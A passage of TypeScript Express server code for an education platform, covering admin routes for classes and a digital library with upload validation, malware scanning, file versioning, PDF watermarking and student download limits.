    upcomingExams,
    health,
    academicInsights: { weakest: weakestSubjects, strongest: strongestSubjects },
    predicted,
    activity: tenantId ? await auditStore.recentForTenant(tenantId, 8) : [],
  });
});

// ---- admin: Classes (cohorts) ----
app.get("/api/admin/classes", requirePermission("students.view"), (req, res) => {
  const tenantId = currentTenantId(req);
  const yearFilter = typeof req.query.academicYearId === "string" ? req.query.academicYearId : null;
  const yearName = (id?: string | null) => (id ? db.data!.academicYears.find((y) => y.id === id)?.name ?? null : null);
  const classes = db.data!.classes
    .filter((c) => c.tenantId === tenantId && (!yearFilter || c.academicYearId === yearFilter))
    .sort((a, b) => a.name.localeCompare(b.name))
    .map((c) => ({
      id: c.id, name: c.name, code: c.code ?? "", description: c.description ?? "",
      members: c.memberIds.length, assignments: c.assignments.length,
      academicYearId: c.academicYearId ?? null, academicYearName: yearName(c.academicYearId),
    }));
  res.json({ classes });
});

app.post("/api/admin/classes", requirePermission("students.manage"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const name = String(req.body?.name ?? "").trim();
  if (!name) return res.status(400).json({ error: "Class name is required." });
  const academicYearId = typeof req.body?.academicYearId === "string" && req.body.academicYearId
    ? (db.data!.academicYears.some((y) => y.id === req.body.academicYearId && y.tenantId === tenantId) ? req.body.academicYearId : null)
    : null;
  const cls = { id: nanoid(10), tenantId: tenantId ?? undefined, name, code: String(req.body?.code ?? "").trim(), description: String(req.body?.description ?? "").trim(), memberIds: [], assignments: [], createdAt: now(), academicYearId };
  db.data!.classes.push(cls);
  await db.upsert("classes", cls);
  await recordAudit(req, "class.created", name);
  res.json({ class: cls });
});

// Makes a class for every class name on a student's profile and puts those students in it — for students who were added before
// this happened automatically. Only ever adds; nobody is taken out of a class.
app.post("/api/admin/classes/auto-fill", requirePermission("students.manage"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const students = db.data!.users.filter((u) => u.tenantId === tenantId && u.role === "candidate" && u.studentClass?.trim());
  const r = await autoPlaceInClasses(tenantId, students);
  if (!r) return res.status(500).json({ error: "Could not sort the students into classes." });
  if (r.createdClasses.length || r.placed) await recordAudit(req, "classes.auto_filled", `+${r.createdClasses.length} classes, ${r.placed} students placed`);
  res.json({ classesCreated: r.createdClasses.length, studentsPlaced: r.placed, studentsWithClass: students.length });
});

// Classes that have this exam assigned (for the Exam Builder audience panel).
app.get("/api/admin/exams/:id/classes", requirePermission("exams.edit"), (req, res) => {
  const examId = req.params.id;
  const tenantId = currentTenantId(req);
  const classes = db.data!.classes
    .filter((c) => c.tenantId === tenantId && c.assignments.some((a) => a.examId === examId))
    .map((c) => {
      const last = [...c.assignments].filter((a) => a.examId === examId).sort((a, b) => b.assignedAt.localeCompare(a.assignedAt))[0];
      return { id: c.id, name: c.name, members: c.memberIds.length, scheduledStart: last?.scheduledStart ?? null };
    });
  res.json({ classes });
});

app.get("/api/admin/classes/:id", requirePermission("students.manage"), (req, res) => {
  const cls = db.data!.classes.find((c) => c.id === req.params.id && c.tenantId === currentTenantId(req));
  if (!cls) return res.status(404).json({ error: "Class not found." });
  const members = cls.memberIds
    .map((id) => db.data!.users.find((u) => u.id === id && u.role === "candidate"))
    .filter(Boolean)
    .map((u) => ({ id: u!.id, name: u!.name, email: u!.email, studentClass: u!.studentClass ?? null }));
  const assignments = [...cls.assignments]
    .sort((a, b) => b.assignedAt.localeCompare(a.assignedAt))
    .map((a) => {
      const exam = db.data!.exams.find((e) => e.id === a.examId);
      const memberSet = new Set(cls.memberIds);
      const regs = db.data!.registrations.filter((r) => r.examId === a.examId && memberSet.has(r.candidateId));
      const submitted = regs.filter((r) => r.status === "submitted").length;
      const ats = (db.data!.attempts ?? []).filter((at) => at.examId === a.examId && memberSet.has(at.candidateId));
      const scores = ats.map((at) => at.score).filter((s): s is number => typeof s === "number");
      const avgScore = scores.length ? Math.round(scores.reduce((s, v) => s + v, 0) / scores.length) : null;
      const passing = scores.filter((s) => s >= (exam?.passingScore ?? 50)).length;
      const passRate = scores.length ? Math.round((passing / scores.length) * 100) : null;
      return { ...a, examTitle: exam?.title ?? "Examination", memberCount: cls.memberIds.length, submitted, avgScore, passRate };
    });
  const academicYearName = cls.academicYearId ? db.data!.academicYears.find((y) => y.id === cls.academicYearId)?.name ?? null : null;
  res.json({ class: { id: cls.id, name: cls.name, code: cls.code ?? "", description: cls.description ?? "", academicYearId: cls.academicYearId ?? null, academicYearName }, members, assignments });
});

app.patch("/api/admin/classes/:id", requirePermission("students.manage"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const cls = db.data!.classes.find((c) => c.id === req.params.id && c.tenantId === tenantId);
  if (!cls) return res.status(404).json({ error: "Class not found." });
  const b = req.body ?? {};
  if (typeof b.name === "string" && b.name.trim()) cls.name = b.name.trim();
  if (typeof b.code === "string") cls.code = b.code.trim();
  if (typeof b.description === "string") cls.description = b.description.trim();
  if ("academicYearId" in b) {
    cls.academicYearId = b.academicYearId && db.data!.academicYears.some((y) => y.id === b.academicYearId && y.tenantId === tenantId) ? b.academicYearId : null;
  }
  await db.upsert("classes", cls);
  res.json({ ok: true });
});

app.delete("/api/admin/classes/:id", requirePermission("students.manage"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const cls = db.data!.classes.find((c) => c.id === req.params.id && c.tenantId === tenantId);
  if (!cls) return res.status(404).json({ error: "Class not found." });
  db.data!.classes = db.data!.classes.filter((c) => c.id !== cls.id);
  await db.remove("classes", cls.id);
  res.json({ ok: true });
});

// ---- admin: digital library / DLRMS ----
// coverImage follows the exact same convention as Exam.coverImage: a
// validated data:image/ URL, no separate file storage. There is no in-app
// reader — externalUrl is an optional plain link to the resource's content
// (the recommended way to reference lecture-length video/audio, since direct
// upload is bounded by the data-URL-in-JSONB storage model below).
const BOOK_FILE_MAX = 25_000_000; // matches the express.json limit set for this route
const ALLOWED_RESOURCE_MIME = [
  "application/pdf",
  "application/vnd.openxmlformats-officedocument.wordprocessingml.document", // .docx
  "application/vnd.openxmlformats-officedocument.presentationml.presentation", // .pptx
  "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet", // .xlsx
  "application/zip", "application/x-zip-compressed",
  "audio/mpeg", "audio/mp3", "video/mp4",
  "image/jpeg", "image/png", "image/webp",
];

function sha256OfDataUrl(dataUrl: string): string {
  return createHash("sha256").update(dataUrl.slice(dataUrl.indexOf(",") + 1), "base64").digest("hex");
}
function decodedByteLength(dataUrl: string): number {
  return Buffer.byteLength(dataUrl.slice(dataUrl.indexOf(",") + 1), "base64");
}

/** Best-effort email fan-out when an admin/facilitator opts in to notify
 *  students at publish time. In-app notification is separate — see the
 *  derived /api/notifications feed below, which needs no opt-in. */
async function notifyResourcePublished(book: Book) {
  const url = `${env.appUrl}/library`;
  const subject = `New library resource: ${book.title}`;
  const text = `Hi,\n\nA new resource "${book.title}" (${book.resourceType}) has been added to the library.\n\nView it at ${url}\n\n— Oriole`;
  const bodyHtml = `<p style="margin:0 0 12px;font-size:15px;color:#111827"><strong>New library resource</strong></p>
     <p style="margin:0 0 16px">"${esc(book.title)}" (${esc(book.resourceType)}) has been added to the library.</p>
     ${ctaButton("Open the library", url)}`;
  for (const student of studentsInScope(book)) {
    try { await sendMail(student.email, subject, text, buildHtml(bodyHtml, student.email)); } catch { /* best-effort */ }
  }
}

// Sync field validation only — fileData's page count (if it's a PDF) is
// detected asynchronously by detectPdfPageCount, since that requires
// actually parsing the document.
function validateBookBody(b: Record<string, unknown>, tenantId: string | null): { errors: string[]; book: Partial<Book>; manualTotalPages: number | null; duplicateOf: { id: string; title: string } | null } {
  const errors: string[] = [];
  const title = String(b.title ?? "").trim();
  const author = String(b.author ?? "").trim();
  const genre = String(b.genre ?? BOOK_GENRES[0]);
  const resourceType = String(b.resourceType ?? "") as ResourceType;
  if (!title) errors.push("Title is required.");
  if (!author) errors.push("Author is required.");
  if (!RESOURCE_TYPES.includes(resourceType)) errors.push("A valid resource type is required.");
  if (resourceType === "eBook" && !BOOK_GENRES.includes(genre as BookGenre)) errors.push("A valid genre is required for eBooks.");

  const totalPagesRaw = Number(b.totalPages);
  const manualTotalPages = Number.isFinite(totalPagesRaw) && totalPagesRaw >= 1 ? Math.round(totalPagesRaw) : null;

  let coverImage: string | null = null;
  if (typeof b.coverImage === "string" && b.coverImage.startsWith("data:image/") && b.coverImage.length < 1_500_000) {
    coverImage = b.coverImage;
  } else if (b.coverImage) {
    errors.push("Cover image must be a valid image under ~1MB.");
  }

  let fileData: string | null = null;
  let fileMime: string | null = null;
  let fileSize: number | null = null;
  let checksum: string | null = null;
  let duplicateOf: { id: string; title: string } | null = null;
  const fileName = typeof b.fileName === "string" ? b.fileName.trim().slice(0, 200) : null;
  if (typeof b.fileData === "string" && b.fileData.startsWith("data:")) {
    const mime = b.fileData.slice(5, b.fileData.indexOf(";"));
    if (!ALLOWED_RESOURCE_MIME.includes(mime)) {
      errors.push("Unsupported file type. Allowed: PDF, DOCX, PPTX, XLSX, ZIP, MP3, MP4, JPEG/PNG/WEBP.");
    } else if (b.fileData.length >= BOOK_FILE_MAX) {
      errors.push("The uploaded file must be under ~20MB. For lecture-length video/audio, use an external link instead.");
    } else if (looksLikeMarkupOrScript(b.fileData)) {
      errors.push("That file looks like markup or a script and isn't allowed.");
    } else {
      fileData = b.fileData;
      fileMime = mime;
      fileSize = decodedByteLength(b.fileData);
      checksum = sha256OfDataUrl(b.fileData);
      const existing = db.data!.books.find((bk) => bk.tenantId === tenantId && bk.checksum === checksum);
      if (existing) duplicateOf = { id: existing.id, title: existing.title };
    }
  } else if (b.fileData) {
    errors.push("Invalid file upload.");
  }

  let externalUrl: string | null = null;
  if (typeof b.externalUrl === "string" && b.externalUrl.trim()) {
    try {
      const u = new URL(b.externalUrl.trim());
      if (u.protocol !== "http:" && u.protocol !== "https:") errors.push("The resource link must be a valid http(s) URL.");
      else externalUrl = u.toString();
    } catch { errors.push("The resource link must be a valid URL."); }
  }

  const tags = Array.isArray(b.tags) ? (b.tags as unknown[]).map((t) => String(t).trim()).filter(Boolean).slice(0, 20) : [];
  const difficultyRaw = String(b.difficulty ?? "");
  const difficulty: ResourceDifficulty | null = (RESOURCE_DIFFICULTIES as readonly string[]).includes(difficultyRaw) ? (difficultyRaw as ResourceDifficulty) : null;
  const readingTimeRaw = Number(b.estimatedReadingTime);
  const estimatedReadingTime = Number.isFinite(readingTimeRaw) && readingTimeRaw > 0 ? Math.round(readingTimeRaw) : null;

  const faculty = db.data!.faculties.find((f) => f.id === b.facultyId && f.tenantId === tenantId);
  const department = db.data!.departments.find((d) => d.id === b.departmentId && d.tenantId === tenantId);
  const program = db.data!.programs.find((p) => p.id === b.programId && p.tenantId === tenantId);
  const academicYear = db.data!.academicYears.find((y) => y.id === b.academicYearId && y.tenantId === tenantId);

  const visibilityScope: "institution" | "scoped" = b.visibilityScope === "scoped" ? "scoped" : "institution";
  const classIds = Array.isArray(b.classIds) ? (b.classIds as unknown[]).map(String).filter((id) => db.data!.classes.some((c) => c.id === id && c.tenantId === tenantId)) : [];
  const studentIds = Array.isArray(b.studentIds) ? (b.studentIds as unknown[]).map(String).filter((id) => db.data!.users.some((u) => u.id === id && u.tenantId === tenantId && u.role === "candidate")) : [];

  const status: "draft" | "published" = b.status === "published" ? "published" : "draft";

  let availableFrom: string | null = null;
  if (typeof b.availableFrom === "string" && b.availableFrom.trim()) {
    const d = new Date(b.availableFrom);
    if (Number.isNaN(d.getTime())) errors.push("Scheduled publish date is invalid.");
    else availableFrom = d.toISOString();
  }
  let availableUntil: string | null = null;
  if (typeof b.availableUntil === "string" && b.availableUntil.trim()) {
    const d = new Date(b.availableUntil);
    if (Number.isNaN(d.getTime())) errors.push("Expiry date is invalid.");
    else availableUntil = d.toISOString();
  }

  const downloadLimitRaw = Number(b.downloadLimit);
  const downloadLimit = Number.isFinite(downloadLimitRaw) && downloadLimitRaw > 0 ? Math.round(downloadLimitRaw) : null;

  return {
    errors, manualTotalPages, duplicateOf,
    book: {
      title, author, genre: genre as BookGenre, resourceType,
      coverImage, fileData, fileName, fileMime, fileSize, checksum, externalUrl,
      description: String(b.description ?? "").trim(),
      summary: String(b.summary ?? "").trim() || undefined,
      tags,
      academicYearId: academicYear?.id ?? null, academicYearName: academicYear?.name ?? null,
      semester: String(b.semester ?? "").trim() || undefined,
      facultyId: faculty?.id ?? null, facultyName: faculty?.name ?? null,
      departmentId: department?.id ?? null, departmentName: department?.name ?? null,
      programId: program?.id ?? null, programName: program?.name ?? null,
      course: String(b.course ?? "").trim() || undefined,
      courseCode: String(b.courseCode ?? "").trim() || undefined,
      level: String(b.level ?? "").trim() || undefined,
      instructor: String(b.instructor ?? "").trim() || undefined,
      publisher: String(b.publisher ?? "").trim() || undefined,
      edition: String(b.edition ?? "").trim() || undefined,
      isbn: String(b.isbn ?? "").trim() || undefined,
      language: String(b.language ?? "").trim() || undefined,
      difficulty,
      estimatedReadingTime,
      visibility: { scope: visibilityScope, classIds, studentIds },
      status,
      availableFrom, availableUntil,
      canDownload: b.canDownload !== false,
      canPreview: b.canPreview !== false,
      downloadLimit,
      watermarkPdf: !!b.watermarkPdf,
    },
  };
}

/** Parses an uploaded PDF's page count from its data: URL. Returns null (not
 *  a thrown error) for non-PDF uploads or any other resource type — page
 *  count isn't reliably derivable without a layout engine for those, so they
 *  fall back to a manually-entered page count instead of hard-failing. */
async function detectPdfPageCount(dataUrl: string): Promise<number | null> {
  if (!dataUrl.startsWith("data:application/pdf")) return null;
  try {
    const base64 = dataUrl.slice(dataUrl.indexOf(",") + 1);
    const bytes = Buffer.from(base64, "base64");
    const doc = await PDFDocument.load(bytes, { ignoreEncryption: true });
    return doc.getPageCount();
  } catch {
    return null;
  }
}

// Batch 12 of the permission migration (see test/permissions.test.ts): a new
// "library" category — all 7 book/library routes are GRADERS-gated
// uniformly (view and manage aren't split in the real code), so facilitator
// gets both library.view and library.manage.
app.get("/api/admin/books", requirePermission("library.view"), (req, res) => {
  const tenantId = currentTenantId(req);
  const books = db.data!.books.filter((b) => b.tenantId === tenantId).sort((a, b) => b.createdAt.localeCompare(a.createdAt));
  res.json({ books });
});

app.post("/api/admin/books", requirePermission("library.manage"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const { errors, book: partial, manualTotalPages, duplicateOf } = validateBookBody(req.body ?? {}, tenantId);
  if (errors.length) return res.status(400).json({ errors });
  if (partial.fileData) {
    const scan = await scanForMalware(Buffer.from(partial.fileData.slice(partial.fileData.indexOf(",") + 1), "base64"));
    if (!scan.clean) return res.status(400).json({ errors: [scan.reason!] });
  }

  const detected = partial.fileData ? await detectPdfPageCount(partial.fileData) : null;
  const totalPages = detected ?? manualTotalPages ?? 0;

  const user = currentUser(req)!;
  const book: Book = {
    id: nanoid(10), tenantId: tenantId ?? undefined,
    title: partial.title!, author: partial.author!, genre: partial.genre!, resourceType: partial.resourceType!, totalPages,
    pagesAutoDetected: detected !== null,
    coverImage: partial.coverImage ?? null, fileData: partial.fileData ?? null, fileName: partial.fileName ?? null,
    fileMime: partial.fileMime ?? null, fileSize: partial.fileSize ?? null, checksum: partial.checksum ?? null,
    externalUrl: partial.externalUrl ?? null, description: partial.description ?? "",
    summary: partial.summary, tags: partial.tags ?? [],
    academicYearId: partial.academicYearId ?? null, academicYearName: partial.academicYearName ?? null,
    semester: partial.semester, facultyId: partial.facultyId ?? null, facultyName: partial.facultyName ?? null,
    departmentId: partial.departmentId ?? null, departmentName: partial.departmentName ?? null,
    programId: partial.programId ?? null, programName: partial.programName ?? null,
    course: partial.course, courseCode: partial.courseCode, level: partial.level, instructor: partial.instructor,
    publisher: partial.publisher, edition: partial.edition, isbn: partial.isbn, language: partial.language,
    difficulty: partial.difficulty ?? null, estimatedReadingTime: partial.estimatedReadingTime ?? null,
    visibility: partial.visibility!, status: partial.status!, availableFrom: partial.availableFrom ?? null, availableUntil: partial.availableUntil ?? null,
    canDownload: partial.canDownload!, canPreview: partial.canPreview!, downloadLimit: partial.downloadLimit ?? null, watermarkPdf: partial.watermarkPdf,
    version: 1, viewCount: 0, downloadCount: 0,
    uploadedBy: user.id, createdAt: now(),
  };
  db.data!.books.push(book);
  await db.upsert("books", book);
  await recordAudit(req, book.status === "published" ? "book.published" : "book.uploaded", book.title);
  if (book.status === "published" && req.body?.notifyEmail) notifyResourcePublished(book).catch(() => {});
  res.json({ book, duplicateOf });
});

app.patch("/api/admin/books/:id", requirePermission("library.manage"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const book = db.data!.books.find((b) => b.id === req.params.id && b.tenantId === tenantId);
  if (!book) return res.status(404).json({ error: "Book not found." });
  const wasPublished = book.status === "published";
  const { errors, book: partial, manualTotalPages, duplicateOf } = validateBookBody({ ...book, ...req.body }, tenantId);
  if (errors.length) return res.status(400).json({ errors });

  // Only re-detect / version when a new file was actually uploaded (fileData
  // changed) — don't re-parse or version on every unrelated metadata edit.
  const fileChanged = "fileData" in req.body && req.body.fileData !== book.fileData && !!partial.fileData;
  if (fileChanged) {
    const scan = await scanForMalware(Buffer.from(partial.fileData!.slice(partial.fileData!.indexOf(",") + 1), "base64"));
    if (!scan.clean) return res.status(400).json({ errors: [scan.reason!] });
    const prevVersion: ResourceVersion = {
      id: nanoid(10), tenantId: tenantId ?? undefined, bookId: book.id, version: book.version,
      fileData: book.fileData, fileName: book.fileName, fileMime: book.fileMime, fileSize: book.fileSize, checksum: book.checksum,
      changeLog: typeof req.body?.changeLog === "string" ? req.body.changeLog.trim().slice(0, 300) : undefined,
      uploadedBy: currentUser(req)!.id, createdAt: now(),
    };
    db.data!.resourceVersions.push(prevVersion);
    await db.upsert("resourceVersions", prevVersion);
  }
  const detected = fileChanged && partial.fileData ? await detectPdfPageCount(partial.fileData) : null;
  const totalPages = detected ?? manualTotalPages ?? book.totalPages;

  Object.assign(book, partial, {
    totalPages, pagesAutoDetected: detected !== null ? true : (fileChanged ? false : book.pagesAutoDetected),
    version: fileChanged ? book.version + 1 : book.version,
    updatedAt: now(),
  });
  await db.upsert("books", book);
  await recordAudit(req, fileChanged ? "book.version_added" : "book.updated", book.title);
  if (!wasPublished && book.status === "published" && req.body?.notifyEmail) notifyResourcePublished(book).catch(() => {});
  res.json({ book, duplicateOf });
});

app.get("/api/admin/books/:id/versions", requirePermission("library.view"), (req, res) => {
  const tenantId = currentTenantId(req);
  const book = db.data!.books.find((b) => b.id === req.params.id && b.tenantId === tenantId);
  if (!book) return res.status(404).json({ error: "Book not found." });
  const versions = db.data!.resourceVersions.filter((v) => v.bookId === book.id).sort((a, b) => b.version - a.version);
  res.json({ versions });
});

app.post("/api/admin/books/:id/versions/:versionId/restore", requirePermission("library.manage"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const book = db.data!.books.find((b) => b.id === req.params.id && b.tenantId === tenantId);
  if (!book) return res.status(404).json({ error: "Book not found." });
  const version = db.data!.resourceVersions.find((v) => v.id === req.params.versionId && v.bookId === book.id);
  if (!version) return res.status(404).json({ error: "Version not found." });

  // Snapshot the CURRENT file as a version before restoring, so restoring is itself reversible.
  const snapshot: ResourceVersion = {
    id: nanoid(10), tenantId: tenantId ?? undefined, bookId: book.id, version: book.version,
    fileData: book.fileData, fileName: book.fileName, fileMime: book.fileMime, fileSize: book.fileSize, checksum: book.checksum,
    changeLog: `Replaced by restoring v${version.version}`, uploadedBy: currentUser(req)!.id, createdAt: now(),
  };
  db.data!.resourceVersions.push(snapshot);
  await db.upsert("resourceVersions", snapshot);

  book.fileData = version.fileData ?? null; book.fileName = version.fileName ?? null;
  book.fileMime = version.fileMime ?? null; book.fileSize = version.fileSize ?? null; book.checksum = version.checksum ?? null;
  book.version = book.version + 1;
  book.updatedAt = now();
  await db.upsert("books", book);
  await recordAudit(req, "book.version_restored", `${book.title} → v${version.version}`);
  res.json({ book });
});

app.delete("/api/admin/books/:id", requirePermission("library.manage"), async (req, res) => {
  const id = String(req.params.id);
  const book = db.data!.books.find((b) => b.id === id && b.tenantId === currentTenantId(req));
  if (!book) return res.status(404).json({ error: "Book not found." });
  const related = {
    readingProgress: db.data!.readingProgress.filter((p) => p.bookId === id).map((p) => p.id),
    resourceVersions: db.data!.resourceVersions.filter((v) => v.bookId === id).map((v) => v.id),
    resourceBookmarks: db.data!.resourceBookmarks.filter((b) => b.bookId === id).map((b) => b.id),
    resourceRatings: db.data!.resourceRatings.filter((r) => r.bookId === id).map((r) => r.id),
    resourceDownloadLogs: db.data!.resourceDownloadLogs.filter((d) => d.bookId === id).map((d) => d.id),
  };
  db.data!.books = db.data!.books.filter((b) => b.id !== id);
  db.data!.readingProgress = db.data!.readingProgress.filter((p) => p.bookId !== id);
  db.data!.resourceVersions = db.data!.resourceVersions.filter((v) => v.bookId !== id);
  db.data!.resourceBookmarks = db.data!.resourceBookmarks.filter((b) => b.bookId !== id);
  db.data!.resourceRatings = db.data!.resourceRatings.filter((r) => r.bookId !== id);
  db.data!.resourceDownloadLogs = db.data!.resourceDownloadLogs.filter((d) => d.bookId !== id);
  // Remove just this book's rows, all together — not a rewrite of the whole database.
  await db.transaction(async (tx) => {
    await tx.removeMany("books", [id]);
    for (const [table, ids] of Object.entries(related)) await tx.removeMany(table as keyof Schema, ids);
  });
  await recordAudit(req, "book.deleted", book ? book.title : `Deleted book ${id}`);
  res.json({ ok: true });
});

app.get("/api/admin/library/dashboard", requirePermission("library.view"), (req, res) => {
  const tenantId = currentTenantId(req);
  const books = db.data!.books.filter((b) => b.tenantId === tenantId);
  const bookIds = new Set(books.map((b) => b.id));
  const byType: Record<string, number> = {};
  for (const b of books) byType[b.resourceType] = (byType[b.resourceType] ?? 0) + 1;
  const byStatus = { draft: books.filter((b) => b.status === "draft").length, published: books.filter((b) => b.status === "published").length };
  const totalViews = books.reduce((s, b) => s + (b.viewCount ?? 0), 0);
  const totalDownloads = books.reduce((s, b) => s + (b.downloadCount ?? 0), 0);
  const totalBookmarks = db.data!.resourceBookmarks.filter((bm) => bookIds.has(bm.bookId)).length;
  const storageUsed = books.reduce((s, b) => s + (b.fileSize ?? 0), 0);
  const pendingReviews = books.filter((b) => b.status === "draft").length;

  // Real week-over-week growth in total resource count, from createdAt —
  // no fabricated trend, just a genuine before/after comparison.
  const weekAgo = Date.now() - 7 * 24 * 3600_000;
  const newThisWeek = books.filter((b) => new Date(b.createdAt).getTime() > weekAgo).length;
  const totalAWeekAgo = books.length - newThisWeek;
  const weekOverWeekPct = totalAWeekAgo > 0 ? Math.round((newThisWeek / totalAWeekAgo) * 1000) / 10 : null;

  const bookmarkCounts = new Map<string, number>();
  for (const bm of db.data!.resourceBookmarks) if (bookIds.has(bm.bookId)) bookmarkCounts.set(bm.bookId, (bookmarkCounts.get(bm.bookId) ?? 0) + 1);
  const resources = books.map((b) => ({
    id: b.id, title: b.title, resourceType: b.resourceType, status: b.status,
    viewCount: b.viewCount ?? 0, downloadCount: b.downloadCount ?? 0, bookmarkCount: bookmarkCounts.get(b.id) ?? 0,
    createdAt: b.createdAt,
  }));

  const contributorCounts = new Map<string, number>();
  for (const b of books) contributorCounts.set(b.uploadedBy, (contributorCounts.get(b.uploadedBy) ?? 0) + 1);
  const topContributors = [...contributorCounts.entries()]
    .sort((a, b) => b[1] - a[1]).slice(0, 5)
    .map(([userId, count]) => ({ userId, name: db.data!.users.find((u) => u.id === userId)?.name ?? "Unknown", count }));

  res.json({
    totalResources: books.length, byType, byStatus, totalViews, totalDownloads, totalBookmarks, storageUsed, pendingReviews,
    newThisWeek, weekOverWeekPct, resources, topContributors,
  });
});

// ---- student: browse the library, engage with resources, track progress ----
app.get("/api/books", requireAuth, (req, res) => {
  const user = currentUser(req)!;
  const isStaff = user.role !== "candidate";
  const myProgress = new Map(db.data!.readingProgress.filter((p) => p.candidateId === user.id).map((p) => [p.bookId, p]));
  const myBookmarks = new Set(db.data!.resourceBookmarks.filter((b) => b.candidateId === user.id).map((b) => b.bookId));

  let list = db.data!.books.filter((b) => b.tenantId === user.tenantId && (isStaff || studentCanSeeBook(b, user)));

  const q = String(req.query.q ?? "").trim().toLowerCase();
  if (q) list = list.filter((b) => [b.title, b.author, b.course, b.courseCode, ...(b.tags ?? [])].some((v) => v?.toLowerCase().includes(q)));
  const type = String(req.query.type ?? "");
  if (type) list = list.filter((b) => b.resourceType === type);
  const facultyId = String(req.query.facultyId ?? "");
  if (facultyId) list = list.filter((b) => b.facultyId === facultyId);
  const departmentId = String(req.query.departmentId ?? "");
  if (departmentId) list = list.filter((b) => b.departmentId === departmentId);
  const programId = String(req.query.programId ?? "");
  if (programId) list = list.filter((b) => b.programId === programId);
  const level = String(req.query.level ?? "");
  if (level) list = list.filter((b) => b.level === level);
  const language = String(req.query.language ?? "");
  if (language) list = list.filter((b) => b.language === language);

  const sort = String(req.query.sort ?? "newest");
  list = [...list].sort((a, b) => {
    if (sort === "popular") return (b.viewCount + b.downloadCount) - (a.viewCount + a.downloadCount);
    if (sort === "downloads") return b.downloadCount - a.downloadCount;
    if (sort === "rating") return ratingSummary(b.id).avg - ratingSummary(a.id).avg;
    return b.createdAt.localeCompare(a.createdAt);
  });

  const items = list.map((book) => {
    const rating = ratingSummary(book.id);
    return {
      book, progress: myProgress.get(book.id) ?? null, bookmarked: myBookmarks.has(book.id),
      avgRating: rating.avg, ratingCount: rating.count,
      bookmarkCount: db.data!.resourceBookmarks.filter((bm) => bm.bookId === book.id).length,
    };
  });
  res.json({ items });
});

app.get("/api/books/:id", requireAuth, (req, res) => {
  const user = currentUser(req)!;
  const book = db.data!.books.find((b) => b.id === req.params.id && b.tenantId === user.tenantId);
  if (!book || (user.role === "candidate" && !studentCanSeeBook(book, user))) return res.status(404).json({ error: "Resource not found." });

  const progress = db.data!.readingProgress.find((p) => p.bookId === book.id && p.candidateId === user.id) ?? null;
  const bookmarked = db.data!.resourceBookmarks.some((b) => b.bookId === book.id && b.candidateId === user.id);
  const myRating = db.data!.resourceRatings.find((r) => r.bookId === book.id && r.candidateId === user.id) ?? null;
  const rating = ratingSummary(book.id);
  const relatedResources = db.data!.books
    .filter((b) => b.id !== book.id && b.status === "published" && (user.role !== "candidate" || studentCanSeeBook(b, user)))
    .filter((b) => (book.course && b.course === book.course) || (book.departmentId && b.departmentId === book.departmentId))
    .slice(0, 4);

  res.json({
    book, progress, bookmarked, myRating, avgRating: rating.avg, ratingCount: rating.count,
    bookmarkCount: db.data!.resourceBookmarks.filter((bm) => bm.bookId === book.id).length,
    relatedResources,
  });
});

app.post("/api/books/:id/view", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const book = db.data!.books.find((b) => b.id === req.params.id && b.tenantId === user.tenantId);
  if (!book || (user.role === "candidate" && !studentCanSeeBook(book, user))) return res.status(404).json({ error: "Resource not found." });
  book.viewCount = (book.viewCount ?? 0) + 1;
  await db.upsert("books", book);
  res.json({ viewCount: book.viewCount });
});

app.get("/api/books/:id/download", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const book = db.data!.books.find((b) => b.id === req.params.id && b.tenantId === user.tenantId);
  if (!book || (user.role === "candidate" && !studentCanSeeBook(book, user))) return res.status(404).json({ error: "Resource not found." });
  if (!book.fileData) return res.status(404).json({ error: "This resource has no downloadable file." });
  if (user.role === "candidate") {
    if (!book.canDownload) return res.status(403).json({ error: "Downloading this resource isn't allowed." });
    if (book.downloadLimit != null) {
      const count = db.data!.resourceDownloadLogs.filter((d) => d.bookId === book.id && d.candidateId === user.id).length;
      if (count >= book.downloadLimit) return res.status(403).json({ error: "You've reached the download limit for this resource." });
    }
  }

  const base64 = book.fileData.slice(book.fileData.indexOf(",") + 1);
  let bytes: Buffer = Buffer.from(base64, "base64");
  const mime = book.fileMime || "application/octet-stream";
  if (book.watermarkPdf && mime === "application/pdf") {
    try {
      const doc = await PDFDocument.load(bytes, { ignoreEncryption: true });
      const font = await doc.embedFont(StandardFonts.Helvetica);
      const stamp = `Issued to ${user.name} (${user.email}) · ${new Date().toLocaleDateString()} · Do not redistribute`;
      for (const page of doc.getPages()) page.drawText(stamp, { x: 20, y: 12, size: 7, font, opacity: 0.6 });
      bytes = Buffer.from(await doc.save());
    } catch { /* if watermarking fails, fall back to the unwatermarked original rather than blocking the download */ }
  }

  if (user.role === "candidate") {
    const log: ResourceDownloadLog = { id: nanoid(10), tenantId: user.tenantId, bookId: book.id, candidateId: user.id, at: now() };
    db.data!.resourceDownloadLogs.push(log);
    await db.upsert("resourceDownloadLogs", log);
  }
  book.downloadCount = (book.downloadCount ?? 0) + 1;
  await db.upsert("books", book);

  res.setHeader("Content-Type", mime);
  res.setHeader("Content-Disposition", `attachment; filename="${(book.fileName || book.title).replace(/["\r\n]/g, "")}"`);
  res.send(bytes);
});

/** Serves the file inline for in-platform reading — gated by `canPreview`
 *  (not `canDownload`), and deliberately doesn't touch downloadCount,
 *  downloadLimit, or watermarking: those are download-specific protections,
 *  not relevant to viewing inside the app. */
app.get("/api/books/:id/read", requireAuth, (req, res) => {
  const user = currentUser(req)!;
  const book = db.data!.books.find((b) => b.id === req.params.id && b.tenantId === user.tenantId);
  if (!book || (user.role === "candidate" && !studentCanSeeBook(book, user))) return res.status(404).json({ error: "Resource not found." });
  if (!book.fileData) return res.status(404).json({ error: "This resource has no readable file." });
  if (user.role === "candidate" && !book.canPreview) return res.status(403).json({ error: "Previewing this resource isn't allowed." });

  const base64 = book.fileData.slice(book.fileData.indexOf(",") + 1);
  const bytes = Buffer.from(base64, "base64");
  const mime = book.fileMime || "application/octet-stream";
  res.setHeader("Content-Type", mime);
  res.setHeader("Content-Disposition", `inline; filename="${(book.fileName || book.title).replace(/["\r\n]/g, "")}"`);
  res.send(bytes);
});

app.post("/api/books/:id/bookmark", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
